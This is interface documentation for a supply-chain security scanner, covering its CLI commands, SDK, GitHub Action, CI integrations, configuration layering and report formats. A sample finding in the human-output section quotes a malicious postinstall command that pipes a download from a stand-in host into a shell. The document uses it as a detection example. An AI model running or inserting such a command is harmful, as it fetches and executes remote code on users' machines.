# Interfaces

CLI, SDK, GitHub Action, CI integration, configuration and reporting.

```
  YOU / YOUR PIPELINE                        THE PACKAGE (one wheel, no runtime deps)
  +------------------------+   argv    +--------------------------------------------------+
  | shell, hook, CI job,   |---------->| cordon-scanner (CLI)       cordon_scanner (SDK)  |
  | GitHub Action          |           |   a thin shell over the same engine              |
  +------------------------+<----------|   exit code 0..4 + report files / stdout         |
        ^                              +--------------------------------------------------+
        |  Python import                          |
        +-----------------------------------------+  Scanner, Config, PolicyGate, ...
```

The CLI and the SDK run the same engine; the CLI holds no detection logic.

---

## 1. CLI

### 1.1 Command surface

```
  cordon-scanner <command> [flags]                      (source: cordon-scanner --help)

  +- SCAN AND INSPECT ----------+  +- POLICY ---------------------+  +- THREAT INTEL ----------+
  | scan      folder, file,     |  | rules      list|test|show|   |  | advisories  sync        |
  |           archive, package  |  |            diff|learned      |  | intel       status|     |
  |           URL, image, host  |  | config     validate|explain|  |  |            update|      |
  | clone     scan, then check  |  |            fetch-policy|     |  |            acquire      |
  |           out               |  |            policy-drift      |  | bundle      create|     |
  | pull      scan, then merge  |  | baseline   create|compare    |  |            verify|      |
  | review    what an update   |  | suppress   list|add|prune    |  |            install      |
  |           adds              |  | guard      verify|install|   |  | policy      pull        |
  | inventory what the repo is  |  |            update|shims      |  | decide      JSON in/out |
  | deps      graph + findings  |  | verify     is this install   |  | pr-comment  decisions   |
  | sbom      generate          |  |            genuine           |  +-------------------------+
  | report    convert           |  | notify     test channels     |
  +-----------------------------+  +------------------------------+  +- AI AGENTS -------------+
                                                                     | mcp  serve Cordon (MCP) |
  +- INSTALL, CHECKED FIRST ----------------------------------+      | agent inventory|report| |
  | npm pnpm yarn pip pip3 uv poetry cargo go gem bundler     |      |       mcp-approve|hook |
  | dotnet dart flutter conda mamba composer mvn terraform    |      +-------------------------+
  | tofu helm ansible-galaxy mix docker podman code codium    |
  | cursor brew bazel bazelisk julia nix swift Rscript R pod  |      +- CLOUD ------------------+
  | cabal gradle conan opam vcpkg                             |      | login logout whoami     |
  +-----------------------------------------------------------+      | runner                  |
                                                                     +-------------------------+
  GENERAL: help, completion bash|zsh|fish
```

Each install command (`cordon-scanner npm install ...`) scans what the package manager would
fetch, then lets it proceed or refuses. `guard shims` writes small scripts named after each
package manager into a directory, so a plain `npm install` goes through Cordon once that
directory is first on `PATH`. `cordon-scanner help <command>` prints any command's help.

Commands that change something: `guard`, `baseline create`, `suppress add|prune`, `clone`,
`pull`, `bundle create|install`, `advisories sync`, `intel update`, `config fetch-policy`,
`policy pull`. The rest read and report.

There is no `--force`, no `--no-verify`, and no flag that runs a scan and exits 0 whatever it
finds. The one way to accept a finding is a suppression, which is reviewable, expiring and
recorded in the output.

### 1.2 `cordon-scanner scan`

```
  TARGET                     SOURCE (what bytes are read)             SELECTION
  +--------------------+     +-----------------------------+
  | ./dir  ./file      |---->| working tree                |<----  --include / --exclude GLOB
  | archive            |     | git index    (--staged)     |<----  --staged | --tracked |
  | pkg:<type>/n@v     |     | git tracked  (--tracked)    |       --git-diff REF
  | pkg:docker/img@tag |     | git diff vs REF             |
  | --host [ROOT]      |     | archive members, in memory  |
  +--------------------+     +--------------+--------------+
                                            |
                                            v
          config layers  ----->   +---------------------+   ----->  ScanResult
          (policy, repo, flags)   | engine: detectors   |           findings, dependencies,
                                  | + rule packs        |           stats, complete
                                  +---------------------+                |
                                                                         v
        --baseline, --vex, suppressions ---->  PolicyGate  --->  exit code 0|1|4
        --format FMT[:PATH] (repeat)  ---->    reporters  --->  stdout and files
```

`TARGET` is one path (default `.`): a directory, a file, an archive, or a package URL
(`pkg:npm/name@1.0.0`; npm, pypi, cargo, gem, nuget, golang, hex, pub, maven; `pkg:docker/...`
for an image). A package or image URL needs `--online`. `--host` reads TARGET as the root of an
installed system (default `/`), with `--home DIR` adding one user's own installs.

| Group | Flags |
|---|---|
| Selection | `--include GLOB`, `--exclude GLOB` (repeat); `--staged` (the git index, not the working tree), `--tracked`, `--git-diff REF` (one of the three); `--history` (blobs no longer in the tree, for secrets); `--no-expand` (do not open archives found in a directory) |
| Detectors, rules | `--detector ID`, `--no-detector ID` (organisation policy may forbid it: exit 3), `--rules PATH`, `--advisories PATH` (JSON advisory database in place of the bundled one), `--rule-file RULES`, `--rule-module-data MODULE=FILE`, `--clamav SOCKET` |
| Report and gate | `--severity LEVEL`, `--confidence LEVEL`, `--fail-on LEVEL` (one severity; default `high`), `--fail-on-incomplete`, `--hardening`, `--baseline PATH`, `--vex PATH`, `--config PATH`, `--policy PATH` |
| Output | `--format FMT[:PATH]` / `-f` (repeat; `text json sarif junit markdown github codeclimate vex facts statement`), `--output PATH` / `-o` (single format only), `--evidence none\|masked\|hash_only` (default `masked`), `--quiet`, `--verbose`, `--no-color`, `--progress auto\|always\|never`, `--audit-log PATH` |
| Execution | `--timeout SECONDS`, `--per-file-timeout SECONDS` (default 5; 0 none), `--jobs N` (0 or unset: automatic, at most 16), `--no-cache`, `--cache-dir PATH` |
| Network | `--offline` (no network at all; `CORDON_OFFLINE=1` does the same), `--online` (registry lookups), `--allow-network` (only to fetch a `--policy` URL carrying `#sha256=`), `--registry-token URL=VARIABLE`, `--keyring FILE`, `--verify-secrets` (needs `--online`) |
| Analysis | `--reachability`, `--compare-with PATH` (what this release adds over an earlier one), `--dependency-store DIR`, `--model SERVER`, `--judge MODEL`, `--judge-blocks`, `--judge-max-calls N` |
| Notify, cloud | `--notify CHANNELS`, `--notify-on WHEN`, `--upload`, `--cloud-policy`, `--cloud-url URL` |

`cordon-scanner scan --help` is the full text of every flag. A flag that names an operator-only
power (`--clamav`, `--rule-file`, `--judge`, `--keyring`, `--registry-token`) is never read from
a repository's own configuration, because the scan target must not choose where its own bytes go.

**Network, by default.** Unless `--offline` is given, a scan may fetch the signed threat-intel
feed and the OSV records changed since the bundled database was built. Neither request names
a package; both are the same for everyone. Registry lookups need `--online`. A scan using intel
older than `scan.max_intel_age` is incomplete and says so (`OPERATIONAL.INTEL.STALE`).
`CORDON_NO_ADVISORY_REFRESH=1` skips only the OSV refresh.

**Watching a scan.** `scan` draws one self-rewriting line on standard error, never on standard
output, so a JSON or SARIF report on stdout is unaffected:

```
  stderr:  scanning    [###########---------]  312/521   60%  src/app/handlers.py
  stdout:  the report (when no --output / :PATH)
```

`auto` draws it only when stderr is a terminal and `CI` is unset; `always` forces it; `never`
and `--quiet` suppress it. Paths come from the scanned repository and are escaped before they
reach the terminal, so a filename holding an ANSI sequence cannot rewrite the output.

**Several outputs at once.** A destination attaches to its format with a colon:

```bash
cordon-scanner scan . --format text --format sarif:cordon.sarif
```

Two repeatable flags paired by position fail silently when misordered, so there are none.
`--output` is the shorthand for a single format and is refused where it would be ambiguous.

`--staged` is a source selector, not a filter: it reads the git index, so adding a poisoned file
and restoring the clean one in the working tree does not slip past it. When it, `--tracked` or
`--git-diff` cannot be honoured (not a git repository, an unknown REF) the scan fails with exit 3
rather than falling back to the working tree.

### 1.3 Exit codes

```
                         scan finishes
                              |
          +---------+---------+----------+-----------+
          |         |         |          |           |
     no failure  failure   Cordon      bad config,  degraded scan
     met         met       itself      policy or    and --fail-on-
          |         |      failed      override     incomplete set
          v         v         v          v           v
          0         1         2          3           4
        clean    findings  scanner     config     incomplete
                            error      error
```

- `if cordon-scanner scan .; then deploy; fi` is correct with no flags; any non-zero code fails safe.
- 2 and 3 are separate so a pipeline can tell "the scanner broke" from "the configuration is wrong".
- 4 exists because a timed-out scan treated as clean is a missed finding. It is opt-in
  (`--fail-on-incomplete`, or `policy.fail_on_incomplete`) so a first run on a large repository
  does not break the pipeline.
- Codes are stable. Severity is never encoded in the exit code. 126, 127 and 128+N belong to the shell.

`cordon-scanner verify` uses its own set (0 verified, 1 modified, 3 not a site-packages
directory, 4 not verified); see `cordon-scanner verify --help`.

### 1.4 Human output

`scan` prints each file's findings, the rule id, a one-line message and a summary. `-v` adds the
evidence, the score derivation and the fix for each finding. A run over a package whose
`postinstall` fetches and runs a remote script, with `-v`:

```
cordon 0.7.0 - rulepack 0.2.0 (66a341720d910f35)

CRITICAL MALWARE.INSTALL.FETCH_EXEC.001  risk 100/100
  package.json:1
  malicious - confidence high - detector manifest

  The 'postinstall' script downloads content and runs it. ...

  evidence  postinstall: curl http://evil.example/x | sh

  why       base 90 x 1.00 confidence = 90
            install_time +15 (executes during install or build, as the user, ...)
            network_egress +10 (opens an outbound connection)
            clamped -15 (raw score 115 clamped into 0-100)
            total (clamped 0-100) = 100

  fix       Treat the host as compromised. Do not install this package. ...
```

The `why` block is the risk score computed step by step (base, then one line per factor, then
clamping). A score a reader cannot rebuild by hand is one they will not trust.

### 1.5 Other commands

```
  rules test ----> runs every rule's declared positive and negative samples
  rules diff BEFORE [AFTER] ----> added / removed / weakened rules
        |                             a removed or weakened rule with provenance kind "incident"
        |                             is marked PROTECTED and the command exits 1
        v
  rules list | show | learned
```

`rules test` is what makes an inert rule impossible to ship: a rule whose pattern stopped
matching still lets the scan succeed, so only an executable sample catches it. `rules diff`
compares two rule packs (files or directories; AFTER defaults to the packs built into the
install).

| Command | What it does |
|---|---|
| `config validate [PATH] [--policy PATH]` | Strict check of a configuration file; exit 0 or 3. |
| `config explain [PATH] [--policy PATH]` | Every effective setting and the layer it came from. |
| `config fetch-policy URL#sha256=<hex>` | Verify an organisation policy against its digest and keep it, so scans read it offline. |
| `config policy-drift VENDORED --published URL#sha256=<hex>` | Exit 1 when a vendored policy copy differs from the published one (compared by digest). |
| `baseline create\|compare [TARGET]` | Record current findings; report findings outside the record. Inside a repository a baseline covers tracked files unless `--all-files`. |
| `suppress list\|add\|prune` | Manage the suppressions in the repository's config (below). |
| `guard install [--global] [--force]` | Writes fail-closed `pre-commit`, `commit-msg`, `pre-push`, `post-checkout` and `post-merge` hooks. `--global` puts them in git's template directory so each new clone starts with them. |
| `guard verify [--manifest-only]`, `guard update` | Check or regenerate the guard hash manifest. |
| `clone URL [DIR]`, `pull [REMOTE] [BRANCH]` | See the flow below. |
| `review --base REF [TARGET]` | Dependency graph against a revision: what each added, upgraded or downgraded package brings. `--online` fetches and compares each old and new release. `--format text\|markdown\|json\|github\|codeclimate\|bitbucket`. |
| `sbom generate [--format cyclonedx\|spdx] [--ai] [--vulnerabilities]` | CycloneDX or SPDX; `--ai` writes the AI bill of materials (CycloneDX 1.6). |
| `deps [--direct-only] [--online]` | Dependency graph with each package's findings beside it. |
| `report convert PATH -f FMT` | Re-render a saved JSON result in another format, without re-scanning. |
| `advisories sync [--only ECO...] [--os FAMILY...] [--bundle URL\|DIR]` | Refresh the local advisory data from OSV, or install a signed advisory bundle (Ed25519 verified before unpacking). |
| `intel status\|update\|acquire` | Show the intel's source, serial and age; apply the signed feed now; fetch the release data a later offline scan compares against. |
| `bundle create\|verify\|install` | Offline bundle (below). |
| `verify [--online]` | Check this installation against its release (below). |
| `notify test` | Send each configured channel a test message. |
| `mcp`, `agent ...`, `decide`, `pr-comment`, `policy pull`, `runner`, `login`, `logout`, `whoami` | AI-agent, Cordon Cloud and decision commands; see `cordon-scanner help <command>` and the tutorials. |

`clone` and `pull` check code from elsewhere before it reaches the working tree:

```
  clone URL                                       pull [REMOTE] [BRANCH]
  +----------------------+                        +----------------------+
  | clone, no checkout   |                        | fetch the branch     |
  +----------+-----------+                        +----------+-----------+
             v                                               v
  +----------------------+  Cordon defaults and   +----------------------+
  | scan the commit from |  the operator's        | scan the incoming    |
  | git's object store   |  --config only, never  | commit; findings the |
  +----+------------+----+  the incoming code's   | checkout had are not |
       |            |                             | counted again        |
   passes        blocked                          +----+------------+----+
       v            v                                  |            |
   check out   clone removed                       passes        blocked
                                                       v            v
                                          fast-forward (--merge    checkout left
                                          allows a merge commit)   as it was
```

Both block on `--fail-on SEVERITY` (default `critical`); anything malicious always blocks.

`suppress add RULE PATH --justification TEXT [--expires YYYY-MM-DD | --days N]
[--approved-by NAME]` holds a new entry to exactly the rules a scan applies when it reads one:
the rule must exist, a malicious rule cannot be suppressed, the justification (at least 40
characters), expiry and the organisation ceiling (`--policy`) all apply, and it refuses rather
than writing an entry the next scan would reject. `--days` defaults to 30. `prune` removes
expired entries and reports them (`--dry-run` previews). The file is edited as text so its
comments survive, and every write is read back before it atomically replaces the original.

`bundle create SOURCE -o PATH` packs a directory with a `MANIFEST.sha256`; `bundle verify`
and `bundle install BUNDLE --into DIR` refuse a bundle with a modified, missing or extra file,
a traversal member, a symlink or no manifest. See 04-OPERATIONS section 3.2.

`cordon-scanner verify` checks the installed wheel's files against the package's own `RECORD`
(offline: consistent, never "verified"). With `--online` it also checks the wheel's PEP 740
provenance against PyPI and the release workflow's identity. `--target SITE_PACKAGES` verifies
another installation.

---

## 2. SDK

```
  your code
     |
     |  Scanner.for_target(path)      loads configuration as the CLI does:
     v                                repository config under the organisation ceiling
  +----------------------------------------------------------+
  | Scanner                                                  |
  |   .config  (Config)    .scan(path) -> ScanResult         |
  |   .rules               .scan_host(root, home) -> ScanResult
  |                        .inventory(path) -> Repository    |
  +----------------------------+-----------------------------+
                               | ScanResult (frozen)
                               v
  PolicyGate.evaluate(result, scanner.config.policy) -> Verdict
        |                                   |
     verdict.passed                  verdict.exit_code (ExitCode 0, 1 or 4)
        v                                   v
     carry on                    SystemExit(int(verdict.exit_code))
```

```python
from cordon_scanner import PolicyGate, Scanner

scanner = Scanner.for_target("./repository")   # the repository's config, under the org ceiling
result  = scanner.scan("./repository")

for finding in result.findings:
    print(finding.rule_id, finding.severity, finding.location)

verdict = PolicyGate.evaluate(result, scanner.config.policy)
if not verdict.passed:
    raise SystemExit(int(verdict.exit_code))     # the CLI's codes
```

`Scanner.for_target(target, *, config_path=None, policy_path=None, detectors=None, source=None,
**overrides)` is the supported constructor. `Scanner(config)` skips the organisation ceiling and
the withholding of powers from a configuration found inside the scan target; use it only for a
`Config` you built on purpose.

### 2.1 Public objects

The public surface is `cordon_scanner.__all__`; a test holds this table to it. Anything else is
internal and may change in a minor release.

| Object | Purpose |
|---|---|
| `Scanner` | `for_target()`, `scan()`, `scan_host()`, `inventory()`; attributes `config`, `rules` |
| `Config` | `default`, `from_file`, `from_dict`, `with_overrides`, `explain`, `discover` |
| `ConfigResolver` | Loads a repository's configuration under an organisation policy, as `for_target` does |
| `Policy` / `OrgConstraints` | Failure thresholds; an organisation's ceiling |
| `PolicyGate` / `Verdict` | `PolicyGate.evaluate(result, policy)` returns `Verdict(exit_code, reason, triggering)` with `.passed` |
| `ScanResult` | `findings`, `dependencies`, `stats`, `complete`, `content_complete`, `advisory_complete`, `repository`, versions and hashes |
| `Finding` / `Location` / `Evidence` / `RiskScore` | Frozen dataclasses |
| `Baseline` / `Suppression` | Known findings; accepted ones with an expiry |
| `Rule` | Loaded rule metadata |
| `Repository` / `Project` / `Dependency` / `Hook` / `Capability` | Inventory types |
| `Severity` / `Confidence` / `Category` / `Scope` / `RedactionMode` / `ExitCode` | Enums |
| `Limits` / `ScanStats` | The bounds a scan works within; what it read and how long it took |
| `__version__` / `RULEPACK_VERSION` / `SCHEMA_VERSION` | Engine, rule pack and result schema versions |
| `CordonError` and subclasses | `ConfigError`, `DetectorError`, `LimitExceeded`, `PolicyViolationError`, `RulePackError`, `SourceError`, `UnsafePatternError` |

### 2.2 Guarantees

- Results are immutable: frozen dataclasses, so a caller cannot edit a result and re-serialise it
  as if a scan produced it.
- A `Scanner` is reusable: rules are compiled once at construction, not per scan. Two `Scanner`s
  with different configs can coexist in one process.
- Output is deterministic: identical inputs give identical findings in a stable order.
- Bounded memory: `Limits` caps what a scan holds; reaching a limit reports an `OPERATIONAL`
  finding and marks the result incomplete.
- No streaming API. Manifest hooks found during the collection pass change how every later
  finding is scored, so detection cannot begin until that pass completes.
- Nothing executes code from the target; the network is used only as section 1.2 describes.

### 2.3 Embedding example

```python
from cordon_scanner import Scanner, Config, Category

cfg = Config.from_dict({
    "scan": {
        "detectors": {"manifest": True, "dependency": True, "secrets": True},
        "offline": True,
        "limits": {"total_timeout": 300},
    },
})

scanner = Scanner(cfg)

for finding in scanner.scan("/srv/checkout").findings:
    if finding.category is Category.MALICIOUS:
        quarantine(finding)          # your code
```

---

## 3. GitHub Action

### 3.1 Flow

```
  workflow event
       |
       v
  +----------------------+  pull_request_target
  | action/action.yml    |--------------------->  fail: "will not run under
  | (composite)          |                        pull_request_target"
  +----------+-----------+
             | otherwise
             v
  +----------------------+   requirements.txt present        no pin
  | Install Cordon       |-------------------------+---------------------+
  | pip --require-hashes |   install, hash-checked |  fail, unless       |
  +----------+-----------+                         |  allow-unverified-  |
             |                                     |  install: true      |
             v                                     +---------------------+
  verify-install: true --> cordon-scanner verify --online  (fails unless verified)
             |
      mode = scan                               mode = decide
             |                                        |
             v                                        v
  cordon-scanner scan --format github      cordon-scanner decide --lock --point ci_gate
        --format json:cordon-result.json     < decide-question  > cordon-decision.json
        --format sarif:<sarif-file>           (+ pr-comment when decide-comment: true)
             |
             +--> job summary, outputs: findings, complete, sarif-file
             +--> upload-sarif (category: cordon), even when the gate failed
             +--> dependency-review: true on a pull request --> cordon-scanner review
                      --base <PR base sha>; summary, annotations, optional PR comment
```

### 3.2 Usage

```yaml
- uses: Threx-code/cordon/action@<sha>     # pin by commit, not tag
  with:
    fail-on: high
```

### 3.3 Inputs

Every input reaches the script through the environment, never interpolated into the script text.

| Input | Default | Meaning |
|---|---|---|
| `target` | `.` | Path or archive to scan |
| `config` | discovered | Repository configuration file |
| `policy` | none | Organisation policy file (a ceiling) |
| `severity` | `low` | Report at or above |
| `fail-on` | `high` | Fail the job at or above |
| `fail-on-incomplete` | `true` | A degraded scan fails the job |
| `sarif` / `sarif-file` | `true` / `cordon.sarif` | Produce and name the SARIF file |
| `evidence` | `masked` | `none`, `masked` or `hash_only` |
| `working-directory` | `.` | Directory to run in |
| `verify-install` | `false` | Run `cordon-scanner verify --online` after installing |
| `allow-unverified-install` | `false` | Install a ref that carries no hash pin |
| `upload` | `false` | Upload results to Cordon Cloud with the job's OIDC identity |
| `cloud-url` | Cordon Cloud | Set a fixed value, never from `github.event.*` |
| `dependency-review` | `false` | On a pull request, run `cordon-scanner review` against the base |
| `dependency-review-online` | `false` | Also fetch and compare each changed package's releases |
| `dependency-review-comment` | `false` | Post the review as a pull request comment, updated in place |
| `mode` | `scan` | `scan` or `decide` |
| `decide-question`, `decide-comment`, `decide-platform-url`, `decide-owner` | none / `false` | Decide mode: the question file and the pull request comment |

Outputs: `findings` (findings that met the failure policy, excluding suppressed and operational
ones), `sarif-file`, `complete`.

### 3.4 Permissions

```yaml
permissions:
  contents: read           # checkout
  security-events: write   # upload SARIF
  pull-requests: write     # dependency-review-comment or decide-comment
  id-token: write          # upload: true (OIDC)
```

### 3.5 Properties of the action itself

- **Refuses `pull_request_target`.** That trigger gives a job a writable token and the base
  repository's secrets while it may check out untrusted code.
- **Composite action**, so there is no `node_modules` in its own supply chain.
- **Installs with `--require-hashes`.** `action/requirements.txt` carries the digests of the
  published artefacts and is committed on the commit the release tag points at, so pinning the
  action by SHA also pins what pip downloads. A ref with no pin refuses to install.
- **Fails closed.** If Cordon cannot run, the step fails.
- Third-party actions it calls are pinned to commit SHAs.

---

## 4. CI/CD integration

The contract is one binary: exit codes plus files. No CI system needs bespoke support in the engine.

```
  CI system ----- runs ----->  cordon-scanner scan  ----- writes ----->  SARIF / JSON / JUnit
     ^                              |                                         |
     |                              | exit 0|1|2|3|4                          v
     +---- gate on exit code -------+                                 platform's report UI
```

| System | Integration | Ships as |
|---|---|---|
| GitHub Actions | Composite action, SARIF upload, dependency review | `action/` |
| GitLab CI | Job template | `ci/gitlab/cordon.gitlab-ci.yml` |
| Jenkins | Pipeline snippet and shared-library step | `ci/jenkins/Jenkinsfile.snippet`, `ci/jenkins/vars/cordonScan.groovy` |
| Azure DevOps | Pipeline task | `ci/azure/cordon-task.yml` |
| Bitbucket | Pipe and Code Insights report | `ci/bitbucket/` |
| CircleCI | Orb | `ci/circleci/orb.yml` |
| Buildkite | Pipeline | `ci/buildkite/pipeline.yml` |
| Any other | Container step | `ci/generic/scan.sh` |
| pre-commit | `.pre-commit-hooks.yaml`: `cordon-scanner` (`scan --staged --fail-on critical --quiet`, pre-commit) and `cordon-scanner-full` (`scan --fail-on high --quiet`, pre-push) | repository root |
| Git hooks | `cordon-scanner guard install` | built in |

Generic contract, as `ci/generic/scan.sh` runs it (read-only source, no network, one writable
output directory):

```bash
docker run --rm --network none -e CORDON_OFFLINE=1 --read-only --cap-drop ALL \
  --security-opt no-new-privileges --user 65534:65534 \
  -v "$PWD:/scan:ro" -v "$PWD/out:/out" \
  ghcr.io/threx-code/cordon:<version> \
  scan /scan --fail-on high --format text --format sarif:/out/cordon.sarif
# 0 clean, 1 findings, 2 scanner error, 3 config error, 4 incomplete
```

### 4.1 Recommended gate policy

```
  pre-commit      --fail-on critical          fast; never the thing people bypass
  pull request    --fail-on high              the gate that holds the line
  push to main    --fail-on high              same
  nightly         --fail-on medium            non-blocking: makes the backlog visible
  release         --fail-on medium --fail-on-incomplete     a degraded scan must not pass
```

`--fail-on` takes one severity. To fail on a category whatever its severity, set
`policy.fail_on` in the configuration (`- category: malicious`).

---

## 5. Configuration

The full key reference is `docs/10-CONFIGURATION.md`. This section is the shape.

### 5.1 Layering and precedence

```
  +------------------------------------------------------------------+
  | CLI flags                                          (highest)     |
  +------------------------------+-----------------------------------+
                                 v
  +------------------------------------------------------------------+
  | Organisation policy   --policy PATH or URL#sha256=..., else      |
  |                       CORDON_POLICY          acts as a CEILING   |
  +------------------------------+-----------------------------------+
                                 v     (a repo config that breaks the ceiling: exit 3)
  +------------------------------------------------------------------+
  | Repository config     --config PATH, else the first of           |
  |                       cordon.yaml, cordon.yml, .cordon.yaml,     |
  |                       .cordon.yml at the root (YAML only)        |
  +------------------------------+-----------------------------------+
                                 v
  +------------------------------------------------------------------+
  | Built-in defaults                                  (lowest)      |
  +------------------------------------------------------------------+
```

A configuration file discovered inside the scan target is part of the untrusted input: raising
limits and adding rule packs from it are withheld, and an exclusion it adds is recorded and
reported. `--config` names a file the operator chose.

### 5.2 Repository config

```yaml
# cordon.yaml - validated strictly; unknown keys are an error, not a warning.
version: 1

scan:
  severity_threshold: medium      # report at or above
  confidence_threshold: medium
  detectors:                      # id: true|false; ids as in `scan --detector ID`
    manifest: true
    secrets: true
    dependency: true
    advisory: true
  exclude:
    - node_modules/
    - "**/*.generated.go"
  minified:                       # scanned, but exempt from length-based heuristics only
    - "**/*.min.js"
  limits:
    max_file_bytes: 10485760
    max_total_bytes: 5368709120
    max_files: 200000
    per_file_timeout: 5
    total_timeout: 900
    max_archive_ratio: 200
    max_archive_depth: 8
    max_archive_entries: 50000
  max_intel_age: 604800           # seconds; older intel makes the scan incomplete

policy:
  fail_on:
    - critical
    - high
    - category: malicious         # any severity
  fail_on_incomplete: false
  accept_no_feed: [homebrew]      # ecosystems no advisory source covers: reported as unchecked
  advisory_domains: [infrastructure, container, cicd]   # reported, not a reason to stop a release

evidence: masked                  # none | masked | hash_only

suppressions:
  - rule: SUSPECT.REGISTRY.SELF_PUBLISH.001
    path: scripts/release.mjs
    justification: >
      The release script publishes this package from the release workflow.
      It is repository tooling, left out of the published files, so nothing
      that installs the package runs it.
    approved_by: security-team
    expires: 2027-01-01

rules:
  packs: [cordon-builtin]
  extra: [.cordon/rules/org.yaml]
  disabled: []
```

Top-level keys: `version`, `scan`, `policy`, `evidence`, `suppressions`, `rules`, `notify`.
Further `scan` keys: `include`, `offline`, `reachability`, `expand_archives`, `intel_feed`,
`allow_plugins`, `profile`, `internal_namespaces`, `allowed_action_owners`. Further `policy`
keys: `min_confidence_to_fail`, `hardening`, `max_major_drift`, `packages`, `licenses`,
`accepted_gaps`.

### 5.3 Organisation policy

The repository keys above, plus the constraints that make it a ceiling:

```yaml
version: 1
name: acme-baseline
issued: 2026-09-08
issuer: security@acme.example

enforce:
  detectors_required: [capability, manifest, lockfile, dependency, advisory]
  min_severity_threshold: medium       # a repo may not set this higher
  min_confidence_threshold: medium
  max_total_timeout: 1800
  allow_network: false
  allow_plugins: false
  allow_extra_rule_packs: false
  allow_limit_increase: false

suppressions:
  max_duration_days: 90
  require_justification: true
  require_approver: true
  forbid_categories: [malicious]       # never suppressible at repo level
  forbid_path_only: true               # every suppression names a rule AND a path

fail_on:
  - critical
  - high
  - category: malicious
```

An organisation policy may also be fetched once with `config fetch-policy URL#sha256=<hex>` and
read offline afterwards. A policy URL must carry a digest, because this document is the ceiling.

### 5.4 Validation rules

- Unknown keys are errors (exit 3). A typo'd `sevrity_threshold` must not silently mean "default".
- Every suppression needs `rule`, `path`, `justification` (at least 40 characters) and `expires`.
- `expires` must be in the future and within the organisation maximum. An expired suppression
  stops suppressing and is reported.
- A repository config that violates the ceiling is exit 3 with the conflict named, never silently
  clamped.
- `policy.fail_on: []` is refused: "fail on nothing" would leave a verdict that looks real.
- Config is data: no expressions, no includes, no environment interpolation.

`cordon-scanner config validate` exits 0 or 3 and is a one-line CI step. `config explain`
prints the effective value of every setting with the layer it came from.

### 5.5 Environment variables

| Variable | Effect |
|---|---|
| `CORDON_OFFLINE=1` | No network at all (as `--offline`) |
| `CORDON_NO_ADVISORY_REFRESH=1` | Skip the OSV refresh only |
| `CORDON_POLICY` | Organisation policy path or URL |
| `CORDON_CACHE_DIR` | Where cache entries live (else `$XDG_CACHE_HOME/cordon`, else `~/.cache/cordon`); the cache's authentication key is not movable by it |
| `CORDON_REGISTRY_TOKENS`, `CORDON_KEYRINGS`, `CORDON_RULE_FILE`, `CORDON_CLAMAV`, `CORDON_JUDGE` | Operator-only counterparts of the flags of the same name |
| `CORDON_NOTIFY_WEBHOOK`, `CORDON_NOTIFY_SLACK`, `CORDON_NOTIFY_TEAMS`, `CORDON_NOTIFY_WEBHOOK_SECRET` | Notification channel URLs and signing secret |
| `CORDON_GITHUB_TOKEN` | Raises GitHub API limits for `--online`; sent to `api.github.com` only |
| `CORDON_MODEL_TOKEN`, `CORDON_CLOUD_URL`, `CORDON_CONFIG_DIR` | Model server token, Cloud API base, sign-in state folder |

---

## 6. Reporting

### 6.1 Separation

```
                      ScanResult
                          |
        +-----------------+------------------+
        v                 v                  v
   json (canonical)   text, markdown,     sarif, junit, codeclimate,
        |             github              vex, facts, statement
        |
        +--> cordon-scanner report convert PATH -f FMT   (any format, no re-scan)
```

The reporting layer never sees the engine and the engine never imports a reporter. A reporter
is a pure function of the result, `render(result, options) -> Iterator[bytes]`, so large results
stream to disk and two reporters over one result cannot disagree. The reporter classes are
internal, not part of `__all__`.

### 6.2 Formats

| Format | Consumer | Notes |
|---|---|---|
| `text` | Humans | Colour only on a terminal; `--no-color` or `NO_COLOR` turns it off |
| `json` | Automation, canonical | Keys: `schema_version`, `engine_version`, `rulepack_version`, `rulepack_hash`, `config_hash`, `complete`, `content_complete`, `advisory_complete`, `findings`, `dependencies`, `stats`, `repository`, `intel`, `verdict` and more; contract in `schemas/cordon-findings-v1.schema.json` |
| `sarif` | GitHub Code Scanning, Azure DevOps, DefectDojo | SARIF 2.1.0 |
| `junit` | Jenkins, Azure, CircleCI test tabs | One testcase per rule; a finding is a failure, a suppressed one is skipped |
| `markdown` | PR comments, summaries | |
| `github` | Actions annotations | |
| `codeclimate` | GitLab Code Quality | |
| `vex` | VEX consumers | |
| `facts`, `statement` | Cordon Cloud | Facts export; in-toto statement |

Bills of materials are separate from scan output: `sbom generate --format cyclonedx|spdx`,
`--ai` for the AI bill of materials, `--vulnerabilities` to embed advisory matches.

### 6.3 SARIF mapping

| SARIF field | Cordon source | Note |
|---|---|---|
| `tool.driver.name`, `version` | `"Cordon"`, engine version | |
| `tool.driver.rules[]` | each rule that fired, sorted by id | `ruleIndex` on a result points into it |
| `rules[].defaultConfiguration.level` | severity | critical and high: `error`; medium: `warning`; low and info: `note` |
| `rules[].properties.security-severity` | risk score / 10, as a string | What GitHub sorts and filters on |
| `rules[].properties.tags` | `security`, the category, the finding's capabilities | `security` makes it a security alert |
| `rules[].help.markdown` | summary, message, remediation, escalations, references | The rule page |
| `results[].level`, `ruleId`, `message.text` | severity, rule id, message | The message holds no evidence |
| `results[].locations[]` | `Location` as `physicalLocation` with `region` | Line, column, `byteOffset`, `byteLength` |
| `results[].partialFingerprints.cordonFingerprint/v1` | `Finding.fingerprint` | How Code Scanning tracks an alert across commits |
| `results[].properties` | `risk`, `confidence`, `category`, `detector`, `riskFactors`, `matchHash` | The score breakdown travels with the result |
| `results[].suppressions[]` | the suppression's justification, expiry, approver | Suppressed findings are emitted when suppressed output is shown |
| `invocations[0].executionSuccessful` | `result.complete` | A degraded scan says so |
| `invocations[0].toolExecutionNotifications` | `OPERATIONAL` findings | |
| `automationDetails.id` | `cordon/<config_hash>` | |
| `versionControlProvenance` | repository URI and revision | When known |
| `properties` (run) | `rulepack`, `rulepackHash`, `configHash`, `complete`, rule gaps | |

`security-severity` is what a platform ranks by (without it every finding looks equally
important) and `partialFingerprints` prevents an alert storm when a file is reformatted.

### 6.4 Redaction in reports

`--evidence masked` (default), `hash_only` and `none` select how much matched text a finding
carries. The stricter of the flag and each rule's own policy wins, so `none` takes effect only
for rules that permit it (no shipped rule does). Secret findings are always hash-only. There is
no mode that prints a secret in full.

`--audit-log PATH` appends one JSON line per scan: `ts`, `event`, `cordon_version`, `rulepack`,
`rulepack_sha256`, `config_sha256`, `policy`, `target_kind`, `repo` (credentials masked),
`revision`, `files_scanned`, `findings` (counts), `suppressions_applied`,
`suppressions_truncated`, `complete`, `duration_ms`, `exit_code`. It never holds file content.
